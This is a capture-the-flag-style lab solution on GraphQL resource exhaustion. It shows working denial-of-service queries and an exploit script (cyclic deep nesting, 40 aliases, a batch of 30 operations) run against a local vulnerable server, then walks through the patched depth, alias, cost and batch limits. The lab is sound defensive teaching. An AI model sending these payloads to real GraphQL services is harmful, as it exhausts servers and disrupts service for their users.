# Solution — Lab 11.1 GraphQL resource exhaustion: depth, cost, aliases and batching

> **Spoiler warning.** This is the full answer. Try both hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 45–60 minutes.
> **Where to run it:** any terminal with Python 3 and `curl` (Linux, macOS, or `make lab-shell`). All commands run from
> `cd modules/11-api-microservices/labs/graphql-cost-limits`. Standard library only; the GraphQL engine is the small `support/minigql.py`.

---

## 1. The bug in one paragraph

`vulnerable/server.py` parses a GraphQL document and executes it immediately:

```python
doc = minigql.parse(op.get("query", ""))
data = minigql.execute(doc, ctx)          # straight to execution
```

and, for a JSON array, does that for every element (`[run_one(op, viewer) for op in payload]`). Nothing estimates how much work a query will cause before running it. The schema is cyclic (`User → posts → Post → comments → Comment → author → User → ...`), each list multiplies the work below it, aliases let one field be repeated side by side, and batching repeats the whole thing per HTTP request. So a 99-byte request can force ~28,600 resolver calls and a 2 KB request ~44,800. In production each resolver call can be a database query: this is an application-layer denial of service. Extra problems: introspection is on, and `User.email` is returned to anyone.

## 2. Background you need

In GraphQL the **client** chooses the shape of the response. The server resolves every field the client lists, once per parent object:

```
 { users {              20 users                         ->     20 calls (+1 for "users")
     posts {            x5 posts each                    ->    100
       comments {       x5 comments each                 ->    500
         author {       1 per comment                    ->    500
           name } } } } }                                ->    500
                                                  total     1,121 resolver calls
```

Three multipliers matter:

| Multiplier | How | Bounded by |
|---|---|---|
| **Depth** through a cycle | `author { posts { comments { author ...` keeps going | depth limit + cost |
| **Width** with aliases | `a0: users {...} a1: users {...} ...` same field, many names | alias cap + cost |
| **Batching** | `[{"query":...}, {"query":...}, ...]` | batch cap + cost summed over the batch |

The defence is **static analysis**: walk the parsed document once, compute an upper bound on resolver calls, and reject before executing. Module README: [section 4, GraphQL hardening](../../README.md#4-graphql-hardening).

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable server and try a normal query

```bash
# dir: modules/11-api-microservices/labs/graphql-cost-limits
python3 vulnerable/server.py 19201 &
PID=$!
curl -s localhost:19201/graphql -d '{"query":"{ users(first: 2) { name posts(first: 1) { title } } }"}'; echo
```

```
{"data": {"users": [{"name": "user0", "posts": [{"title": "post 0"}]}, {"name": "user1", "posts": [{"title": "post 5"}]}]}, "extensions": {"resolverCalls": 7}}
```

`extensions.resolverCalls` is the lab's work meter: 1 (`users`) + 2 (`name`) + 2 (`posts`) + 2 (`title`) = 7.

Arguments are typed: `first` must be an integer. A string is a client error, so even the vulnerable server answers 400 rather than running anything:

```bash
curl -s -w ' HTTP %{http_code}\n' localhost:19201/graphql -d '{"query":"{ users(first: \"x\") { name } }"}'
```

```
{"errors": [{"message": "argument 'first' on 'users' must be an integer, got 'x'"}]} HTTP 400
```

(Earlier versions of this lab passed `first` straight to `int()`, so a string raised an uncaught `ValueError` and the connection closed with an empty reply. Crashing a request handler on bad input is a small DoS in its own right; the resolver now raises `BadArgument`, which the server maps to 400.)

### Step 2 — Map the schema with introspection (LAB step 1)

```bash
curl -s localhost:19201/graphql -d '{"query":"{ __schema { types } }"}'; echo
```

```
{"data": {"__schema": {"types": [{"name": "Query", "fields": ["__schema", "user", "users"]}, {"name": "User", "fields": ["email", "id", "name", "posts"]}, {"name": "Post", "fields": ["author", "comments", "id", "title"]}, {"name": "Comment", "fields": ["author", "body", "id"]}]}}, "extensions": {"resolverCalls": 1}}
```

Draw the object fields as a graph:

```
            posts                comments
   User ───────────► Post ───────────────► Comment
    ▲                  │                      │
    │      author      │                      │
    ├──────────────────┘                      │
    │                 author                  │
    └─────────────────────────────────────────┘
```

**Cycles:** `User → Post → User` (via `Post.author`) and `User → Post → Comment → User` (via `Comment.author`). Every type on a cycle can reach itself, so queries can nest forever.

While you're here, notice the data exposure: anyone can read every user's email.

```bash
curl -s localhost:19201/graphql -d '{"query":"{ users(first: 2) { id name email } }"}'; echo
```

```
{"data": {"users": [{"id": 0, "name": "user0", "email": "user0@example.test"}, {"id": 1, "name": "user1", "email": "user1@example.test"}]}, "extensions": {"resolverCalls": 7}}
```

### Step 3 — Follow the cycle (LAB step 2)

```bash
Q='{ users { posts { comments { author { posts { comments { author { name } } } } } } } }'
echo -n "$Q" | wc -c
curl -s localhost:19201/graphql -d "{\"query\":\"$Q\"}" | python3 -c 'import sys,json;r=json.load(sys.stdin);print("resolverCalls:",r["extensions"]["resolverCalls"], "response bytes:", len(json.dumps(r)))'
```

```
86
resolverCalls: 28621
response bytes: 448171
```

An 86-character query (99 bytes as JSON) caused 28,621 resolver calls and a 448 KB response. That's a ~4,500× amplification on the response alone. Here's how the cost grows with each level of the same chain, measured by sending each prefix of the chain (ending in a scalar) to the server. Depth counts the outer `{ }` as level 1; the annotations on the right were added by hand:

```
depth 2: resolverCalls=21           { users { name } }
depth 3: resolverCalls=121          ... posts
depth 4: resolverCalls=621          ... comments
depth 5: resolverCalls=1121         ... author
depth 6: resolverCalls=3621         ... posts
depth 7: resolverCalls=16121        ... comments
depth 8: resolverCalls=28621        ... author { name }
```

Lists (`posts` ×5, `comments` ×5) multiply; single objects (`author`) don't. Add two more levels and it's ~600,000.

### Step 4 — A depth limit alone isn't enough: aliases (LAB step 3)

Suppose the defender allows depth ≤ 6. A depth-5 subtree costs 1,121; repeat it under 40 aliases at the top level:

```
{ a0: users { posts { comments { author { name } } } }
  a1: users { posts { comments { author { name } } } }
  ...
  a39: users { posts { comments { author { name } } } } }
```

Depth is still 5, but the work is 40 × 1,121 = 44,840 (the exploit sends exactly this; see step 6).

### Step 5 — Depth + per-operation cost isn't enough: batching (LAB step 4)

Now suppose depth ≤ 6 *and* cost ≤ 2,000 per operation. One unaliased subtree costs 1,121, under both limits. Send 30 of them as a JSON array in one HTTP request: 30 × 1,121 = 33,630. Per-operation limits are multiplied by the batch size.

### Step 6 — Run the exploit and stop the server

```bash
python3 exploit/exploit.py 19201; echo "exit code: $?"
kill $PID
```

```
[ deep nesting] request    99 bytes -> HTTP 200, resolverCalls= 28621
[   40 aliases] request  2166 bytes -> HTTP 200, resolverCalls= 44840
[  batch of 30] request  2010 bytes -> HTTP 200, resolverCalls= 33630
max resolver calls from one request: 44840 (threshold 25000)
EXPLOIT SUCCEEDED: a single small request forced unbounded server work
exit code: 0
```

All three exceed the 25,000-call threshold: 28,621 for the deep query, 40 × 1,121 = 44,840 for the aliases and 30 × 1,121 = 33,630 for the batch, the same numbers as the comments in `exploit.py`.

### Step 7 — The patched server (LAB step 5)

```bash
python3 patched/server.py 19201 &
PID=$!
python3 exploit/exploit.py 19201; echo "exit code: $?"
```

```
[ deep nesting] request    99 bytes -> HTTP 400, resolverCalls=     0, error: query depth 8 exceeds 6
[   40 aliases] request  2166 bytes -> HTTP 400, resolverCalls=     0, error: 40 aliases exceeds 5
[  batch of 30] request  2010 bytes -> HTTP 400, resolverCalls=     0, error: batch size must be 1..3
max resolver calls from one request: 0 (threshold 25000)
EXPLOIT FAILED: every expensive query was rejected before execution
exit code: 1
```

`resolverCalls = 0` on every rejection: the decision was made from the document alone, before any resolver ran. Each attack happens to trip the cheapest check first. The **cost budget** is what catches the variants that dodge those checks:

```bash
# depth 6 (allowed), no aliases, but expensive
curl -s localhost:19201/graphql -d '{"query":"{ users { posts { comments { author { posts { title } } } } } }"}'; echo
# 3 operations (allowed batch size), each 1,121: the SUM is checked
S='{"query":"{ users { posts { comments { author { name } } } } }"}'
curl -s localhost:19201/graphql -d "[$S,$S,$S]"; echo
# a large page size
curl -s localhost:19201/graphql -d '{"query":"{ users(first: 1000) { name } }"}'; echo
# 6 aliases
curl -s localhost:19201/graphql -d '{"query":"{ a: user(id: 1) { name } b: user(id: 2) { name } c: user(id: 3) { name } d: user(id: 4) { name } e: user(id: 5) { name } f: user(id: 6) { name } }"}'; echo
```

```
{"errors": [{"message": "query cost 3621 exceeds 2000"}], "extensions": {"resolverCalls": 0}}
{"errors": [{"message": "query cost 3363 exceeds 2000"}], "extensions": {"resolverCalls": 0}}
{"errors": [{"message": "'first' must be an integer in 1..50"}], "extensions": {"resolverCalls": 0}}
{"errors": [{"message": "6 aliases exceeds 5"}], "extensions": {"resolverCalls": 0}}
```

A non-integer `first` is caught by the same range check, at validation time:

```bash
curl -s -w ' HTTP %{http_code}\n' localhost:19201/graphql -d '{"query":"{ users(first: \"x\") { name } }"}'
```

```
{"errors": [{"message": "'first' must be an integer in 1..50"}], "extensions": {"resolverCalls": 0}} HTTP 400
```

And a single 1,121-cost query is allowed. The static estimate matches the real work exactly:

```bash
curl -s localhost:19201/graphql -d "$S" | python3 -c 'import sys,json;r=json.load(sys.stdin);print("errors:",r.get("errors"),"resolverCalls:",r["extensions"]["resolverCalls"])'
```

```
errors: None resolverCalls: 1121
```

Field-level authorization on `email` (viewer is user 1 via the `X-User-Id` header, normally set by the gateway):

```bash
curl -s localhost:19201/graphql -H 'X-User-Id: 1' -d '{"query":"{ users(first: 2) { id email } }"}'; echo
```

```
{"data": {"users": [{"id": 0, "email": null}, {"id": 1, "email": "user1@example.test"}]}, "extensions": {"resolverCalls": 5}}
```

Then the functional check, and stop the server:

```bash
python3 exploit/exploit.py 19201 --legit; echo "exit code: $?"
kill $PID
```

```
legit query: HTTP 200, 5 users, resolverCalls=186, emails={0: None, 1: None, 2: None, 3: 'user3@example.test', 4: None}
small batch: HTTP 200 -> [{'data': {'user': {'name': 'user1'}}, 'extensions': {'resolverCalls': 2}}, {'data': {'user': {'name': 'user2'}}, 'extensions': {'resolverCalls': 2}}]
introspection: HTTP 400 -> introspection is disabled
LEGIT OK
exit code: 0
```

A realistic page (5 users × 3 posts × 3 comments with authors) costs 186 and works; a batch of 2 works; introspection is off.

## 4. The exploit, explained line by line

From `exploit/exploit.py`:

```python
DEEP = "{ users { posts { comments { author { posts { comments { author { name } } } } } } } }"
```
Attack 1, **depth**: walk `User → Post → Comment → User` twice. Each list level multiplies by 5 (or 20 at the top).

```python
SUBTREE = "users { posts { comments { author { name } } } }"
ALIASED = "{ " + " ".join(f"a{i}: {SUBTREE}" for i in range(40)) + " }"
```
Attack 2, **width**: a depth-5 subtree (cost 1,121) repeated under aliases `a0` … `a39`. GraphQL requires aliases to request the same field twice in one selection set, so the alias count is the giveaway.

```python
BATCH = [{"query": "{ " + SUBTREE + " }"} for _ in range(30)]
```
Attack 3, **batching**: 30 separate operations, no aliases, each modest, in one HTTP body.

```python
def calls(resp):
    items = resp if isinstance(resp, list) else [resp]
    return sum(i.get("extensions", {}).get("resolverCalls", 0) for i in items)
```
Sum the server's work meter across all operations in the response (for batches, one entry per operation).

```python
if best > THRESHOLD:
    print("EXPLOIT SUCCEEDED: a single small request forced unbounded server work")
```
The lab measures *work* (resolver calls), not time, so the result is deterministic on any machine.

## 5. The fix, explained

Before: parse → execute. After: parse → **validate everything** → execute. The core is `analyze()`:

```python
def analyze(selections, type_name="Query", depth=1, multiplier=1):
    max_depth, aliases, cost = depth, 0, 0
    for f in selections:
        if f.name.startswith("__") and not INTROSPECTION:
            raise GraphQLError("introspection is disabled")
        spec = SCHEMA[type_name].get(f.name)
        if spec is None:
            raise GraphQLError(f"Cannot query field '{f.name}' on type '{type_name}'")
        if f.alias:
            aliases += 1
        cost += multiplier                                 # this field resolves once per parent object
        if spec["kind"] == "scalar" or f.selections is None:
            continue
        size = 1
        if spec["kind"] == "list":
            first = f.args.get("first")
            if first is None:
                size = spec["assumed_size"]                # schema's upper bound for the list
            elif not isinstance(first, int) or isinstance(first, bool) or not 1 <= first <= MAX_PAGE:
                raise GraphQLError(f"'first' must be an integer in 1..{MAX_PAGE}")
            else:
                size = first
        d, a, c = analyze(f.selections, spec["type"], depth + 1, multiplier * size)
        max_depth, aliases, cost = max(max_depth, d), aliases + a, cost + c
        if depth > MAX_DEPTH:          # early exit keeps the walk itself cheap
            break
    return max_depth, aliases, cost
```

Work it by hand for `{ users { posts { title } } }`: `users` costs 1 (multiplier 1), children get multiplier 20; `posts` costs 20, children get 20×5 = 100; `title` costs 100. Total 121, which is exactly what the executor would do.

And `handle()`:

```python
batch = payload if isinstance(payload, list) else [payload]
if not 1 <= len(batch) <= MAX_BATCH:                     # MAX_BATCH = 3
    return 400, ...
for op in batch:                       # validate EVERYTHING before running ANYTHING
    doc, aliases, cost = validate(op)  # size <= 4 KB, parse, depth <= 6, aliases <= 5
    docs.append(doc); total_cost += cost; total_aliases += aliases
if total_aliases > MAX_ALIASES: raise ...                # budgets apply to the SUM over the batch
if total_cost > MAX_COST: raise ...                      # MAX_COST = 2000
...
ctx = minigql.Context(viewer_id=viewer, field_authz=True)   # email only for its owner
```

Why each limit closes a hole:

| Limit | Value | Stops |
|---|---|---|
| Request body size | 64 KB | Huge payloads before JSON parsing |
| Query size | 4 KB | Parser work and parser recursion |
| Depth | 6 | Cycles compounding (attack 1) |
| Aliases (summed over batch) | 5 | One field repeated side by side (attack 2), also alias-based brute force |
| `first` range | 1..50 | Asking for a million items; non-integer `first` |
| Cost (summed over batch) | 2,000 | Everything that multiplies: wide lists, nesting within the depth limit, aliases within the alias cap, small batches |
| Batch size | 3 | The request-level multiplier (attack 3) |
| Validate all before executing any | – | Half-executed batches; no work is wasted on rejected requests |
| Introspection off | – | Free schema reconnaissance in production |
| `field_authz=True` | – | `email` leaking to non-owners (property-level authorization) |

Each limit on its own is bypassable (steps 4 and 5 showed how). The cost budget is the general one; the others are cheap, clear early rejections and defence in depth.

**What it still does NOT cover:**
- The model is only as good as `assumed_size`. A resolver that ignores `first`, or a list without an `assumed_size`, makes the bound wrong. Enforce page limits in the resolvers too.
- **Expensive single resolvers** (search, reports) need per-field weights, not cost 1.
- **Fragments, fragment cycles, directives and variables** aren't supported by this mini-engine; a real server needs parser-level limits for them (graphql-js rejects fragment cycles).
- **Many cheap requests**: cost limits stop one big request, not 10,000 small ones. Add a per-client cost budget per minute (like GitHub's API) and rate limiting (Lab 11.3).
- Introspection being off is obscurity, not access control: schemas leak through client bundles and error messages.

## 6. Verify

```bash
# dir: modules/11-api-microservices/labs/graphql-cost-limits
bash test.sh
```

Real output:

```
== exploit vs vulnerable ==
[ deep nesting] request    99 bytes -> HTTP 200, resolverCalls= 28621
[   40 aliases] request  2166 bytes -> HTTP 200, resolverCalls= 44840
[  batch of 30] request  2010 bytes -> HTTP 200, resolverCalls= 33630
max resolver calls from one request: 44840 (threshold 25000)
EXPLOIT SUCCEEDED: a single small request forced unbounded server work
== exploit vs patched ==
[ deep nesting] request    99 bytes -> HTTP 400, resolverCalls=     0, error: query depth 8 exceeds 6
[   40 aliases] request  2166 bytes -> HTTP 400, resolverCalls=     0, error: 40 aliases exceeds 5
[  batch of 30] request  2010 bytes -> HTTP 400, resolverCalls=     0, error: batch size must be 1..3
max resolver calls from one request: 0 (threshold 25000)
EXPLOIT FAILED: every expensive query was rejected before execution
== functional check vs patched ==
legit query: HTTP 200, 5 users, resolverCalls=186, emails={0: None, 1: None, 2: None, 3: 'user3@example.test', 4: None}
small batch: HTTP 200 -> [{'data': {'user': {'name': 'user1'}}, 'extensions': {'resolverCalls': 2}}, {'data': {'user': {'name': 'user2'}}, 'extensions': {'resolverCalls': 2}}]
introspection: HTTP 400 -> introspection is disabled
LEGIT OK
PASS: exploit succeeds on vulnerable, fails on patched
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `{"errors": [{"message": "bad JSON"}]}` | Shell quoting broke the JSON (often double quotes inside double quotes). | Put the JSON in single quotes, or store it in a variable with single quotes as in step 7. |
| `HTTP 400` with `must be an integer` | A non-integer argument such as `first: "x"` or `first: "5"` (a string, even if it looks like a number). | Use bare integers: `first: 5`. Both servers reject strings before running anything. |
| `Cannot query field 'x' on type 'Y'` | Field doesn't exist on that type; e.g. `title` is on `Post`, not `User`. | Re-read the introspection output (step 2). |
| `Field 'posts' of type 'Post' needs a selection set` | Object/list fields need `{ ... }` with at least one subfield. | Add a scalar subfield like `{ title }`. |
| Your patched server rejects the `--legit` query | Cost limit too low, or you count `first` wrong, or depth off by one. | The legit query must cost 186 and have depth 5; print `analyze()`'s output for it. |
| Your patch passes the exploit but a 3-item batch of 1,121-cost queries gets through | Cost is checked per operation instead of summed over the batch. | Add up `cost` (and aliases) for every operation before executing any. |
| `Address already in use` | Earlier server still on 19201. | `kill $PID` or find it with `ps aux \| grep server.py`. |

## 8. Check your understanding

1. Compute by hand the cost of `{ users(first: 2) { posts { comments(first: 1) { body } } } }`.
<details><summary>Answer</summary>
`users` = 1; children multiplier 2. `posts` = 2; children multiplier 2×5 = 10. `comments` = 10; children multiplier 10×1 = 10. `body` = 10. Total 1 + 2 + 10 + 10 = 23.
</details>

2. Why isn't a depth limit enough on its own?
<details><summary>Answer</summary>
Width multiplies too: aliases repeat a shallow but expensive subtree side by side (40 × 1,121 at depth 5), and wide lists (`first: 1000`) are expensive at depth 2. Depth only bounds one dimension.
</details>

3. Why must the cost and alias budgets be summed over the whole batch?
<details><summary>Answer</summary>
Otherwise each operation gets its own budget and the batch size multiplies the allowed work: 30 operations × 1,121 = 33,630 even with a 2,000 per-operation cap. Summing makes the budget per HTTP request; capping the batch size bounds it further.
</details>

4. Why does the patched server validate every operation in a batch before executing any of them?
<details><summary>Answer</summary>
So a request that will be rejected costs nothing. If it executed operations as it validated them, an attacker could put the expensive operations first and a deliberately invalid one last, getting the work done and the rejection anyway.
</details>

5. The cost model assumes `posts` returns at most 5 items. What happens if a resolver ignores `first` or the data grows?
<details><summary>Answer</summary>
The static bound becomes an underestimate and the server does more work than it validated. Enforce `first`/page caps inside resolvers (or use connection-style pagination with a hard server cap), keep `assumed_size` honest, and compare executed resolver counts to estimates in monitoring to spot drift.
</details>
